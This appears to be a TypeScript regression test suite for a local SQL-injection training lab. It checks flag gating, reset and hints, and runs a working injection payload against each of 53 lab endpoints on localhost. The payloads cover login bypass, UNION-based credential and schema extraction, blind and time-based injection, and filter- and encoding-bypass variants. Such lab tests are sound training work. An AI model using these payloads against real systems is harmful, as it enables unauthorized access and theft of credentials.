/**
 * Automated regression test suite.
 *
 * Spawns the real server as a subprocess (same as `npm run dev`, against
 * a throwaway test database) and exercises the actual HTTP API — no
 * mocking. Run with: npm test
 *
 * Covers:
 *  1. Structural invariants across ALL labs (catalog shape, no flag leaks,
 *     reveal-flag gating, flag validation, reset, hints).
 *  2. A curated sample of REAL exploits spanning every category/tier,
 *     using known-good payloads — catches functional regressions in the
 *     vulnerable logic itself, not just the engine plumbing around it.
 */
import { spawn, ChildProcess } from "node:child_process";
import { unlinkSync, existsSync } from "node:fs";
import path from "node:path";

const BASE = "http://localhost:3000";
const DB_PATH = path.join(process.cwd(), "server", "db", "lab.sqlite");

let passed = 0;
let failed = 0;
const failures: string[] = [];

function ok(condition: boolean, label: string) {
  if (condition) {
    passed++;
  } else {
    failed++;
    failures.push(label);
    console.log(`  ✗ FAIL: ${label}`);
  }
}

async function jfetch(pathAndQuery: string, init?: RequestInit): Promise<any> {
  const res = await fetch(BASE + pathAndQuery, init);
  let body: any = null;
  try {
    body = await res.json();
  } catch {
    body = null;
  }
  return { status: res.status, body };
}

function postJson(pathAndQuery: string, data: unknown, extraHeaders?: Record<string, string>) {
  return jfetch(pathAndQuery, {
    method: "POST",
    headers: { "Content-Type": "application/json", ...(extraHeaders ?? {}) },
    body: JSON.stringify(data),
  });
}

function getWith(pathAndQuery: string, extraHeaders?: Record<string, string>) {
  return jfetch(pathAndQuery, { headers: extraHeaders });
}

/** Reveals and returns the flag for a lab whose exploit has already fired. */
async function revealFlag(id: string): Promise<string | null> {
  const { status, body } = await getWith(`/api/labs/${id}/reveal-flag`);
  if (status !== 200) return null;
  return body?.flag ?? null;
}

async function fullCycle(id: string, exploitFn: () => Promise<boolean>) {
  console.log(`\n[${id}]`);

  // Fresh state check: reveal-flag must 403 before exploitation.
  const preReveal = await getWith(`/api/labs/${id}/reveal-flag`);
  ok(preReveal.status === 403, `${id}: reveal-flag 403s before exploitation`);

  // Run the actual exploit.
  const exploited = await exploitFn();
  ok(exploited, `${id}: exploit produced exploited:true`);

  // Flag must now be revealable, and correctly validated.
  const flag = await revealFlag(id);
  ok(!!flag && flag.startsWith("SQLILAB{"), `${id}: reveal-flag returns a well-formed flag after exploitation`);

  if (flag) {
    const wrong = await postJson(`/api/labs/${id}/flag`, { flag: "SQLILAB{wrong}" });
    ok(wrong.body?.correct === false, `${id}: incorrect flag is rejected`);

    const correct = await postJson(`/api/labs/${id}/flag`, { flag });
    ok(correct.body?.correct === true, `${id}: correct flag is accepted`);
    ok(correct.body?.progress?.completed === true, `${id}: progress marks completed after correct submission`);
  }

  // Reset must fully revert state.
  const resetRes = await postJson(`/api/labs/${id}/reset`, {});
  ok(resetRes.body?.ok === true, `${id}: reset returns ok`);

  const postResetDetail = await getWith(`/api/labs/${id}`);
  ok(postResetDetail.body?.progress?.completed === false, `${id}: reset clears completed`);
  ok(postResetDetail.body?.progress?.exploitConfirmed === false, `${id}: reset clears exploitConfirmed`);

  const postResetReveal = await getWith(`/api/labs/${id}/reveal-flag`);
  ok(postResetReveal.status === 403, `${id}: reveal-flag 403s again after reset`);
}

async function testHints(id: string, expectedCount: number) {
  const detail = await getWith(`/api/labs/${id}`);
  ok(detail.body?.totalHints === expectedCount, `${id}: reports ${expectedCount} hints`);

  for (let i = 1; i <= expectedCount; i++) {
    const res = await postJson(`/api/labs/${id}/hint`, {});
    ok(res.body?.hintNumber === i, `${id}: hint #${i} returned in order`);
  }
  const overflow = await postJson(`/api/labs/${id}/hint`, {});
  ok(overflow.status === 400, `${id}: requesting past the last hint 400s`);

  await postJson(`/api/labs/${id}/reset`, {});
}

// ---------------------------------------------------------------------
// Structural sweep across every lab
// ---------------------------------------------------------------------
async function structuralSweep() {
  console.log("\n=== Structural sweep (all labs) ===");
  const catalog = await getWith("/api/labs");
  ok(Array.isArray(catalog.body) && catalog.body.length === 53, "catalog returns exactly 53 labs");

  let leaks = 0;
  for (const entry of catalog.body ?? []) {
    if (entry.status !== "available") continue;
    const res = await getWith(`/api/labs/${entry.id}/interact`);
    const raw = JSON.stringify(res.body ?? {});
    if (raw.includes("SQLILAB{")) {
      leaks++;
      console.log(`  ✗ FLAG LEAK detected in ${entry.id}`);
    }
  }
  ok(leaks === 0, "no flag leaks across baseline /interact calls for any available lab");
}

// ---------------------------------------------------------------------
// uiPersona assignment validation — catches config mistakes that
// wouldn't show up as a broken *exploit* (the checks above already cover
// that) but would make a lab look broken or empty in the UI: an invalid
// persona value, a persona assigned to a multi-step lab (where the
// wizard shell always wins, making the persona dead config), or a
// persona assigned to a lab whose result is a bare single-boolean
// "blind signal" object — which would render as a permanently empty
// product grid / table instead of the meaningful signal a plain or
// Blind-category shell would show.
// ---------------------------------------------------------------------
async function validateUiPersonas() {
  console.log("\n=== uiPersona assignment validation ===");

  const catalog = await getWith("/api/labs");
  const VALID_PERSONAS = new Set(["storefront", "dataConsole", "preferences", "headerInspector", "contactForm"]);

  for (const entry of catalog.body ?? []) {
    if (entry.status !== "available") continue;
    const detail = await getWith(`/api/labs/${entry.id}`);
    const spec = detail.body?.interactionSpec;
    const persona: string | undefined = spec?.uiPersona;
    if (!persona) continue;

    ok(VALID_PERSONAS.has(persona), `${entry.id}: uiPersona "${persona}" is a recognized value`);

    const hasActions = !!spec?.actions?.length;
    ok(!hasActions, `${entry.id}: uiPersona is not set alongside multi-step actions (wizard shell would win, making it dead config)`);

    // Fetch the lab's natural (baseline) response shape. Storefront's
    // card grid only ever renders array results — a bare signal object
    // would show as "No results." unhelpfully. DataConsole now renders
    // any object shape (including single-boolean signals) as a clean
    // key:value readout, so it isn't subject to this check.
    const baseline = await getWith(`/api/labs/${entry.id}/interact`);
    const result = baseline.body?.result;
    const isNonArrayObject = result && typeof result === "object" && !Array.isArray(result);
    ok(
      !(persona === "storefront" && isNonArrayObject),
      `${entry.id}: uiPersona "storefront" is assigned to an array-shaped result (not a bare signal object, which would render as permanently empty)`
    );
  }
}
// previously-verified exploit payload. Ends with a completeness check
// that fails loudly if a lab exists in the catalog without a
// corresponding test here (or vice versa) — catches silently-missing
// coverage automatically as labs are added or removed in the future.
// ---------------------------------------------------------------------
const testedIds = new Set<string>();

async function fullCycleTracked(id: string, exploitFn: () => Promise<boolean>) {
  testedIds.add(id);
  await fullCycle(id, exploitFn);
}

async function fullExploitCoverage() {
  console.log("\n=== Full exploit coverage (all 53 labs) ===");

  // ---- Beginner ----
  await fullCycleTracked("b01-basic-string", async () => {
    const r = await getWith("/api/labs/b01-basic-string/interact?" + new URLSearchParams({ q: "' OR '1'='1" }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("b02-basic-numeric", async () => {
    const r = await getWith("/api/labs/b02-basic-numeric/interact?" + new URLSearchParams({ id: "1 OR 1=1" }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("b03-get-parameter", async () => {
    const r = await getWith("/api/labs/b03-get-parameter/interact?" + new URLSearchParams({ catId: "1 OR 1=1" }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("b04-post-parameter", async () => {
    const r = await postJson("/api/labs/b04-post-parameter/interact", { username: "x' OR '1'='1" });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("b05-login-form", async () => {
    const r = await postJson("/api/labs/b05-login-form/interact", { username: "admin' -- ", password: "x" });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("b06-search-parameter", async () => {
    const r = await getWith("/api/labs/b06-search-parameter/interact?" + new URLSearchParams({ q: "' OR '1'='1" }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("b07-product-id", async () => {
    const r = await getWith("/api/labs/b07-product-id/interact?" + new URLSearchParams({ id: "1 OR 1=1 -- " }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("b08-category-parameter", async () => {
    const r = await getWith(
      "/api/labs/b08-category-parameter/interact?" + new URLSearchParams({ cat: "Books' OR '1'='1" })
    );
    return r.body?.exploited === true;
  });

  await fullCycleTracked("b09-cookie-based", async () => {
    const r = await getWith("/api/labs/b09-cookie-based/interact", { Cookie: "theme=light' OR '1'='1" });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("b10-hidden-parameter", async () => {
    const r = await postJson("/api/labs/b10-hidden-parameter/interact", {
      promoTier: "standard' OR '1'='1' -- ",
    });
    return r.body?.exploited === true;
  });

  // ---- Intermediate ----
  await fullCycleTracked("i01-url-parameter", async () => {
    const r = await getWith("/api/labs/i01-url-parameter/interact?" + new URLSearchParams({ ref: "SAVE10' OR '1'='1' -- " }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("i02-http-header", async () => {
    const r = await getWith("/api/labs/i02-http-header/interact", { "X-Client-Region": "US' OR '1'='1' -- " });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("i03-username-only", async () => {
    const r = await postJson("/api/labs/i03-username-only/interact", { username: "admin' -- ", password: "whatever" });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("i04-password-field", async () => {
    const r = await postJson("/api/labs/i04-password-field/interact", { username: "admin", password: "' OR '1'='1" });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("i05-multi-parameter-login", async () => {
    const r = await postJson("/api/labs/i05-multi-parameter-login/interact", {
      username: "merchant_portal' -- ",
      password: "whatever",
    });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("i06-column-count", async () => {
    const r = await getWith(
      "/api/labs/i06-column-count/interact?" + new URLSearchParams({ id: "0 UNION SELECT 9999,9999,9999,9999 -- " })
    );
    return r.body?.exploited === true;
  });

  await fullCycleTracked("i07-displayable-column", async () => {
    const r = await getWith(
      "/api/labs/i07-displayable-column/interact?" + new URLSearchParams({ id: "0 UNION SELECT 'one','two','three','four' -- " })
    );
    return r.body?.exploited === true;
  });

  await fullCycleTracked("i08-basic-union", async () => {
    const r = await getWith(
      "/api/labs/i08-basic-union/interact?" + new URLSearchParams({ id: "0 UNION SELECT id, password, username, 1 FROM lab_users -- " })
    );
    return r.body?.exploited === true;
  });

  await fullCycleTracked("i09-error-discovery", async () => {
    const r = await getWith("/api/labs/i09-error-discovery/interact?" + new URLSearchParams({ id: "abc" }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("i10-boolean-blind", async () => {
    const r = await getWith("/api/labs/i10-boolean-blind/interact?" + new URLSearchParams({ id: "1 OR 1=1 -- " }));
    return r.body?.exploited === true;
  });

  // ---- Advanced ----
  await fullCycleTracked("a01-admin-auth", async () => {
    const r = await postJson("/api/labs/a01-admin-auth/interact", {
      token: "x' UNION SELECT 'forged','admin','admin',1 -- ",
    });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("a02-role-based-auth", async () => {
    const r = await postJson("/api/labs/a02-role-based-auth/interact", {
      username: "alice",
      password: "alice123",
      requestedRole: "admin' OR '1'='1' -- ",
    });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("a03-extract-user-data", async () => {
    const r = await getWith(
      "/api/labs/a03-extract-user-data/interact?" + new URLSearchParams({ orderId: "0 UNION SELECT id, username, password FROM lab_users -- " })
    );
    return r.body?.exploited === true;
  });

  await fullCycleTracked("a04-extract-db-info", async () => {
    const r = await getWith(
      "/api/labs/a04-extract-db-info/interact?" +
        new URLSearchParams({ orderId: "0 UNION SELECT 1, name, type FROM sqlite_master WHERE type='table' -- " })
    );
    return r.body?.exploited === true;
  });

  await fullCycleTracked("a05-enumerate-tables", async () => {
    const r = await getWith(
      "/api/labs/a05-enumerate-tables/interact?" +
        new URLSearchParams({ orderId: "0 UNION SELECT 1, group_concat(name), 'x' FROM sqlite_master WHERE type='table' -- " })
    );
    return r.body?.exploited === true;
  });

  await fullCycleTracked("a06-enumerate-columns", async () => {
    const r = await getWith(
      "/api/labs/a06-enumerate-columns/interact?" +
        new URLSearchParams({ orderId: "0 UNION SELECT 1, name, type FROM pragma_table_info('lab_users') -- " })
    );
    return r.body?.exploited === true;
  });

  await fullCycleTracked("a07-error-extraction", async () => {
    const r = await getWith("/api/labs/a07-error-extraction/interact?" + new URLSearchParams({ view: "lab_internal_audit" }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("a08-content-blind", async () => {
    const r = await getWith("/api/labs/a08-content-blind/interact?" + new URLSearchParams({ id: "1 OR 1=1 -- " }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("a09-length-blind", async () => {
    const r = await getWith("/api/labs/a09-length-blind/interact?" + new URLSearchParams({ id: "1 OR 1=1" }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("a10-second-order-profile", async () => {
    await postJson("/api/labs/a10-second-order-profile/interact", {
      action: "save_profile",
      bio: "x' UNION SELECT username, password FROM lab_users -- ",
    });
    const r = await postJson("/api/labs/a10-second-order-profile/interact", { action: "view_admin_directory" });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("ob01-order-by-blind", async () => {
    const payload = "(CASE WHEN (LENGTH((SELECT password FROM lab_users WHERE username='admin'))>10) THEN name ELSE price END)";
    const r = await getWith("/api/labs/ob01-order-by-blind/interact?" + new URLSearchParams({ sort: payload }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("lo01-limit-offset", async () => {
    const payload = "(SELECT CASE WHEN ((SELECT COUNT(*) FROM lab_users WHERE role='admin')=1) THEN 0 ELSE 6 END)";
    const r = await getWith("/api/labs/lo01-limit-offset/interact?" + new URLSearchParams({ offset: payload }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("dc01-dynamic-column", async () => {
    const payload = "(SELECT password FROM lab_users WHERE username='admin')";
    const r = await getWith("/api/labs/dc01-dynamic-column/interact?" + new URLSearchParams({ highlight: payload }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("rp01-reporting-feature", async () => {
    const payload = "x' UNION SELECT username, 1, password FROM lab_users -- ";
    const r = await getWith("/api/labs/rp01-reporting-feature/interact?" + new URLSearchParams({ category: payload }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("cq01-complex-query", async () => {
    const r = await getWith("/api/labs/cq01-complex-query/interact?" + new URLSearchParams({ catId: "1) OR (1=1" }));
    return r.body?.exploited === true;
  });

  // ---- Expert ----
  await fullCycleTracked("e01-time-blind", async () => {
    const payload =
      "1 AND (SELECT COUNT(*) FROM (WITH RECURSIVE cnt(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM cnt WHERE x<3000000) SELECT x FROM cnt))>0";
    const r = await getWith("/api/labs/e01-time-blind/interact?" + new URLSearchParams({ id: payload }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("e02-filtered-blind", async () => {
    const r = await getWith("/api/labs/e02-filtered-blind/interact?" + new URLSearchParams({ id: "999 OR 1=1 /*" }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("e03-second-order-ticket", async () => {
    await postJson("/api/labs/e03-second-order-ticket/interact", {
      action: "submit_ticket",
      subject: "x' UNION SELECT username, password FROM lab_users /* ",
    });
    const r = await postJson("/api/labs/e03-second-order-ticket/interact", { action: "view_related" });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("e04-api-search", async () => {
    const r = await postJson("/api/labs/e04-api-search/interact", {
      filters: { category: "x' UNION SELECT id, username, password FROM lab_users -- " },
    });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("e05-union-filter-bypass", async () => {
    const r = await getWith(
      "/api/labs/e05-union-filter-bypass/interact?" +
        new URLSearchParams({ sku: "0 UNION SELECT id, username, password FROM lab_users /*" })
    );
    return r.body?.exploited === true;
  });

  await fullCycleTracked("bc01-blind-char-extraction", async () => {
    const r = await getWith(
      "/api/labs/bc01-blind-char-extraction/interact?" + new URLSearchParams({ position: "1", char: "S" })
    );
    return r.body?.exploited === true;
  });

  // ---- Pro ----
  await fullCycleTracked("p01-multi-step", async () => {
    const r = await postJson("/api/labs/p01-multi-step/interact", {
      name: "x",
      email: "x",
      message: "x' UNION SELECT secret_value FROM lab_pro_vault -- ",
    });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("p02-bug-bounty-order", async () => {
    const payload = "x'UNION/**/SELECT/**/username,password/**/FROM/**/lab_users--";
    const r = await getWith("/api/labs/p02-bug-bounty-order/interact?" + new URLSearchParams({ code: payload }));
    return r.body?.exploited === true;
  });

  await fullCycleTracked("p03-chain-scenario", async () => {
    await postJson("/api/labs/p03-chain-scenario/interact", {
      action: "set_display_name",
      displayName: "x' OR 1=1 /* ",
    });
    const r = await postJson("/api/labs/p03-chain-scenario/interact", { action: "check_rank" });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("p04-blackbox-api", async () => {
    const r = await postJson("/api/labs/p04-blackbox-api/interact", { query: { customerId: "999 OR 1=1 -- " } });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("p05-normalization-bypass", async () => {
    const r = await postJson("/api/labs/p05-normalization-bypass/interact", {
      searchTerm: "x%27 UNION SELECT id, username, password, 1 FROM lab_users%2D%2D ",
    });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("so01-address-order-lookup", async () => {
    await postJson("/api/labs/so01-address-order-lookup/interact", {
      action: "update_address",
      address: "x' UNION SELECT username, password FROM lab_users -- ",
    });
    const r = await postJson("/api/labs/so01-address-order-lookup/interact", { action: "find_nearby_orders" });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("so02-preferred-name-dashboard", async () => {
    await postJson("/api/labs/so02-preferred-name-dashboard/interact", {
      action: "set_preferred_name",
      preferredName: "(SELECT password FROM lab_users WHERE username='admin')",
    });
    const r = await postJson("/api/labs/so02-preferred-name-dashboard/interact", { action: "view_admin_dashboard" });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("lg01-language-cookie", async () => {
    const r = await getWith("/api/labs/lg01-language-cookie/interact", {
      Cookie: "lang=en' UNION SELECT password FROM lab_users WHERE username='admin' -- ",
    });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("ua01-user-agent-header", async () => {
    const r = await getWith("/api/labs/ua01-user-agent-header/interact", {
      "X-Browser-Override": "Chrome' UNION SELECT password FROM lab_users WHERE username='admin' -- ",
    });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("cs01-case-sensitivity-bypass", async () => {
    const r = await getWith(
      "/api/labs/cs01-case-sensitivity-bypass/interact?" +
        new URLSearchParams({ id: "0 union select id,username,password from lab_users" })
    );
    return r.body?.exploited === true;
  });

  await fullCycleTracked("de01-double-encoding", async () => {
    const r = await postJson("/api/labs/de01-double-encoding/interact", {
      q: "x%2527 UNION SELECT id, username, password, 1 FROM lab_users %252D%252D ",
    });
    return r.body?.exploited === true;
  });

  await fullCycleTracked("bl01-bulk-lookup", async () => {
    const r = await postJson("/api/labs/bl01-bulk-lookup/interact", {
      ids: "1,0) UNION SELECT id, username, password FROM lab_users -- ",
    });
    return r.body?.exploited === true;
  });

  // Hint system, spot-checked on a couple of labs with known hint counts.
  await testHints("b01-basic-string", 3);
  await testHints("e01-time-blind", 3);

  // Coverage-completeness check: every lab in the live catalog must have
  // been exercised above, and vice versa. Fails loudly (not silently) if
  // a lab is ever added without a corresponding real-exploit test, or if
  // a test references a lab ID that no longer exists.
  const catalog = await getWith("/api/labs");
  const catalogIds: Set<string> = new Set((catalog.body ?? []).map((x: any) => x.id));
  const missingFromTests = [...catalogIds].filter((id) => !testedIds.has(id));
  const staleInTests = [...testedIds].filter((id) => !catalogIds.has(id));
  ok(missingFromTests.length === 0, `every catalog lab has a real-exploit test (missing: ${missingFromTests.join(", ") || "none"})`);
  ok(staleInTests.length === 0, `no test references a lab ID that no longer exists (stale: ${staleInTests.join(", ") || "none"})`);
  ok(testedIds.size === 53, `exactly 53 unique labs were exploit-tested (got ${testedIds.size})`);
}

// ---------------------------------------------------------------------
// Server lifecycle
// ---------------------------------------------------------------------
function waitForServer(maxWaitMs = 15000): Promise<void> {
  const start = Date.now();
  return new Promise((resolve, reject) => {
    const tick = async () => {
      try {
        const res = await fetch(BASE + "/api/labs");
        if (res.ok) return resolve();
      } catch {
        // not up yet
      }
      if (Date.now() - start > maxWaitMs) return reject(new Error("Server did not become ready in time"));
      setTimeout(tick, 300);
    };
    tick();
  });
}

async function main() {
  if (existsSync(DB_PATH)) unlinkSync(DB_PATH);
  for (const suffix of ["-shm", "-wal"]) {
    if (existsSync(DB_PATH + suffix)) unlinkSync(DB_PATH + suffix);
  }

  console.log("Starting server for regression tests...");
  const server: ChildProcess = spawn("npx", ["tsx", "server/index.ts"], {
    cwd: process.cwd(),
    stdio: "ignore",
    detached: true,
  });

  try {
    await waitForServer();
    console.log("Server ready — running tests.\n");

    await structuralSweep();
    await validateUiPersonas();
    await fullExploitCoverage();
  } finally {
    console.log("\nStopping test server...");
    if (server.pid) {
      try {
        process.kill(-server.pid, "SIGTERM");
      } catch {
        server.kill();
      }
    }
  }

  console.log(`\n${"=".repeat(50)}`);
  console.log(`RESULTS: ${passed} passed, ${failed} failed`);
  if (failed > 0) {
    console.log("\nFailed checks:");
    failures.forEach((f) => console.log(`  - ${f}`));
    process.exitCode = 1;
  } else {
    console.log("All regression checks passed. ✓");
  }
}

main().catch((err) => {
  console.error("Test runner crashed:", err);
  process.exitCode = 1;
});
